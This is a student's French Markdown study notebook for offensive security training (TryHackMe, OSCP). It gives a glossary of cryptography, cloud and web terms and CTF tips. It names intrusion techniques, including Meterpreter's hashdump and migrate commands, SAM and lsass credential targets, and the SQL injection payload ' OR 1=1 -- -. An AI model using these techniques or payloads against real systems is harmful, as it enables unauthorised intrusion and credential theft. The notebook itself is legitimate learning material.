- **Modulo (%)** : le reste d'une division entière. `23 % 6 = 5`. Non réversible, donc précieux en crypto. Résultat toujours entre 0 et n−1.
- **XOR (⊕)** : opération bit à bit qui renvoie 1 si les bits diffèrent. `A ⊕ A = 0`. La même opération chiffre et déchiffre.
- **Chiffrement de César** : décaler chaque lettre de l'alphabet d'un nombre fixe (la clé). `C = (P + clé) % 26`. Cassé par brute-force (25 clés) ou analyse de fréquence.
- **ROT13** : un César de clé 13. Appliqué deux fois, il redonne le message d'origine.
- **One-time pad (masque jetable)** : XOR avec une clé aléatoire aussi longue que le message et utilisée une seule fois. Le seul chiffrement mathématiquement prouvé inviolable.
- **Analyse de fréquence** : casser un chiffrement en comparant la fréquence des lettres du texte chiffré à celle de la langue (le E domine en français et en anglais).
- **Known plaintext (clair connu)** : attaque où l'on connaît une partie du message d'origine, ce qui permet de remonter à la clé. Sur du XOR : `P ⊕ C = K`.
- **CyberChef** : outil web couteau suisse pour encoder, décoder, chiffrer et déchiffrer (base64, ROT13, XOR, hashs...). Réflexe CTF.
- **IaaS / PaaS / SaaS** : les 3 modèles de service cloud (infrastructure / plateforme / logiciel loués).
- **Serverless (FaaS)** : exécuter du code sans gérer de serveur (ex : AWS Lambda).
- **IAM (Identity and Access Management)** : gestion des identités et des droits d'accès dans le cloud.
- **MFA (Multi-Factor Authentication)** : authentification à plusieurs facteurs (mot de passe + code).
- **Moindre privilège (least privilege)** : ne donner que les droits strictement nécessaires.
- **Bucket** : conteneur de stockage d'objets dans le cloud (ex : AWS S3). Public par erreur = fuite de données.
- **VPC (Virtual Private Cloud)** : réseau privé isolé dans le cloud.
- **Responsabilité partagée (shared responsibility)** : le fournisseur sécurise le cloud, le client sécurise ce qu'il met dedans.
- **Symétrique vs asymétrique** : symétrique = une seule clé secrète (rapide) ; asymétrique = paire clé publique/privée (résout le partage de clé).
- **RSA** : chiffrement asymétrique fondé sur la difficulté de factoriser un grand nombre. Clé publique (n, e), clé privée (n, d).
- **Diffie-Hellman** : méthode pour se mettre d'accord sur un secret commun via un canal public, sans le transmettre.
- **Clé publique / clé privée** : la publique se partage et chiffre ; la privée reste secrète et déchiffre (ou signe).
- **Signature numérique** : signer avec sa clé privée, vérifier avec la clé publique. Prouve authenticité + intégrité.
- **Certificat / CA (Certificate Authority)** : prouve l'identité d'un serveur HTTPS via une chaîne de confiance. Let's Encrypt en fournit gratuitement.
- **PGP / GPG** : chiffrement et signature de fichiers et d'emails (GPG = version open source d'OpenPGP).
- **Hachage (hash)** : empreinte de taille fixe, à sens unique, d'une donnée. Sert à l'intégrité et au stockage des mots de passe.
- **Collision** : deux entrées différentes donnant le même hash. MD5 et SHA-1 en sont victimes, donc obsolètes.
- **Salt (sel)** : valeur aléatoire unique ajoutée à un mot de passe avant hachage, pour neutraliser les rainbow tables.
- **Rainbow table** : table géante hash → mot de passe pour cracker instantanément les hashs non salés.
- **MD5 / SHA / NTLM** : algos de hachage (MD5 16 octets et SHA-1 cassés ; SHA-256/512 OK ; NTLM = hash des mots de passe Windows).
- **John the Ripper / Hashcat** : outils pour casser des hashs (John sur CPU, Hashcat sur GPU). `*2john` extrait un hash d'un fichier (ssh, gpg, zip...).
- **HMAC** : hash combiné à une clé secrète, prouve intégrité ET authenticité.
- **Encodage (base64)** : transformer des données pour le transport. Réversible par tous, aucune sécurité (à ne pas confondre avec le chiffrement).
- **PCI DSS** : norme obligatoire pour manipuler des données de cartes bancaires (chiffrement au repos et en transit).
- **tcpdump** : capturer et filtrer le trafic réseau en ligne de commande. Le cousin CLI de Wireshark.
- **Meterpreter** : le payload avancé de Metasploit, un agent qui vit en mémoire de la cible et donne des commandes de post-exploitation (`sysinfo`, `ps`, `migrate`, `hashdump`, `shell`).
- **EternalBlue (MS17-010)** : exploit d'une faille de SMBv1 (Windows), publié en 2017. Moteur de WannaCry et NotPetya. La salle Blue de TryHackMe.
- **SMB (Server Message Block)** : protocole Windows de partage de fichiers et d'imprimantes (port 445). SMBv1 est obsolète et dangereux.
- **Base SAM (Security Account Manager)** : le fichier où Windows stocke les hash des mots de passe locaux (`C:\Windows\System32\config\`).
- **lsass.exe** : le processus Windows qui gère l'authentification et garde des identifiants en mémoire vive. Cible n°1 de Mimikatz.
- **hashdump** : commande Meterpreter qui extrait les hash NTLM de la base SAM. Nécessite les privilèges SYSTEM.
- **migrate** : commande Meterpreter qui déplace l'agent dans un autre processus, pour stabiliser la session et garder les privilèges.
- **NTHash** : la vraie empreinte du mot de passe Windows (la 2e moitié d'une ligne hashdump). Se casse avec John au format `NT`.
- **Loot / Looting** : la phase de pillage après compromission (documents, mots de passe, clés) dans `C:\Users\<user>\Documents`, Desktop, Downloads.
- **Client-side / Server-side** : côté navigateur (contrôles cosmétiques, contournables) vs côté serveur (la vraie sécurité). "Never trust the client."
- **HTTP / HTTPS** : le protocole du web (requête/réponse). HTTPS = HTTP chiffré par TLS.
- **Cookie de session** : petit jeton (ex : `PHPSESSID`) qui permet au serveur de te reconnaître. Le voler = usurper la session.
- **DevTools (F12)** : outils du navigateur pour inspecter le DOM, les requêtes réseau et le stockage (cookies, localStorage).
- **JWT (JSON Web Token)** : jeton d'auth en 3 parties base64 (`header.payload.signature`). Le payload est lisible par tous.
- **API** : interface qui permet à des programmes de se parler. **REST** = style d'API sur HTTP + JSON. **Endpoint** = une URL d'API.
- **CRUD** : les 4 opérations sur une base de données : Create (INSERT), Read (SELECT), Update, Delete.
- **SQLi (injection SQL)** : injecter du SQL via une saisie non filtrée. Exemple culte : `' OR 1=1 -- -`. Défense : requêtes préparées.
- **SQLMap** : outil qui détecte et exploite les injections SQL automatiquement.
- **Burp Suite** : proxy d'interception, l'outil n°1 du test d'applis web (Proxy, Repeater, Intruder).
- **Proxy** : intermédiaire qui voit et modifie le trafic entre le navigateur et le serveur.
- **Payload** : la charge utile, le morceau de code/donnée malveillant qu'on injecte.
- **Fuzzing** : envoyer des milliers d'entrées variées pour trouver une faille ou un comportement anormal.
- **Hydra** : outil de brute-force d'authentification (SSH, FTP, formulaires web).
- **Reverse shell** : la cible se connecte à l'attaquant (passe les pare-feu sortants). **Bind shell** : la cible ouvre un port, l'attaquant s'y connecte.
- **Stabilisation TTY** : transformer un shell instable (nc) en vrai terminal interactif (`python3 -c 'import pty...'`, `stty raw -echo`).
- **AppSec (sécurité applicative)** : sécuriser les applications web/API contre les failles logicielles (injection, auth, autorisations). Le cœur de ton cap.

---

## 5. Techniques par thème

### Énumération web
- **Trouver les pages cachées d'un site :** lancer Gobuster avec une wordlist sur l'URL cible. Les pages trouvées (ex : /admin) sont des points d'entrée potentiels.

### Trouver un flag (méthodes rencontrées)
- **Flag = contenu d'un fichier :** `cat fichier` (le grand classique).
- **Flag dans un fichier caché** (nom commençant par `.`) : `ls -a` pour le repérer, puis `cat .fichier`.
- **Flag dans un fichier téléchargé :** `wget URL` pour le récupérer, puis `cat fichier` pour le lire (wget ne montre pas le contenu).
- **Flag noyé dans un gros fichier ou un log :** `grep "THM" fichier` pour isoler la ligne.
- **Réflexe si "fichier introuvable" :** `pwd` (où suis-je ?) puis `ls -a` (le fichier est-il vraiment là, bien orthographié ?).

### Élévation de privilèges
- (à compléter)

### Active Directory
- (à compléter, gros morceau pour l'OSCP)

---

## 6. Astuces, pièges, à retenir

- Toujours bien ÉNUMÉRER avant d'attaquer. Une grande partie du pentest, c'est de l'énumération patiente.
- **Format de réponse (TryHackMe/HackTheBox), le piège qui fait perdre 20 min :** quand une réponse "correcte" est refusée, ce n'est presque jamais l'info qui est fausse, c'est le **format**. Réflexes, dans l'ordre : (1) recopier la chaîne EXACTE ; (2) **traquer l'espace en trop en fin de ligne** (le piège n°1 quand on copie depuis le terminal) ; (3) respecter la casse ; (4) cliquer sur l'**indice (💡)** à côté du champ, il révèle le format attendu (nombre de mots/caractères).
- **Nom + version d'un logiciel :** souvent la chaîne de la colonne **VERSION** de `nmap -sV`. MAIS le champ veut parfois une forme **plus courte** : c'est l'indice en étoiles qui tranche.
- **Décoder l'indice en étoiles (`****** ******/*.***`), le vrai raccourci :** chaque `*` = **un caractère**, et les espaces, `/`, `.` sont **littéraux** (ils font partie de la réponse). Tu déduis la forme exacte attendue : `****** ******/*.***` = deux mots de 6 lettres + `/` + version courte → `Apache Tomcat/X.XXX`, et NON la longue chaîne `Apache Tomcat/Coyote JSP engine 1.1`. Pour la version précise d'un serveur, force une page d'erreur : `curl http://IP:PORT/nexistepas` affiche souvent `Apache Tomcat/X.X.XX` en pied de page.
- (à enrichir au fil des galères)

---

## 7. Liens utiles

- Room faite : Offensive Security Intro (https://tryhackme.com/room/offensivesecurityintro)
- (cheatsheets externes à ajouter)

---

> **Portabilité :** ce fichier est en Markdown, lisible partout. Pour l'avoir sur tous mes appareils, le synchroniser via un dossier cloud (OneDrive/Drive) ou l'ouvrir dans Obsidian (qui a une app mobile).
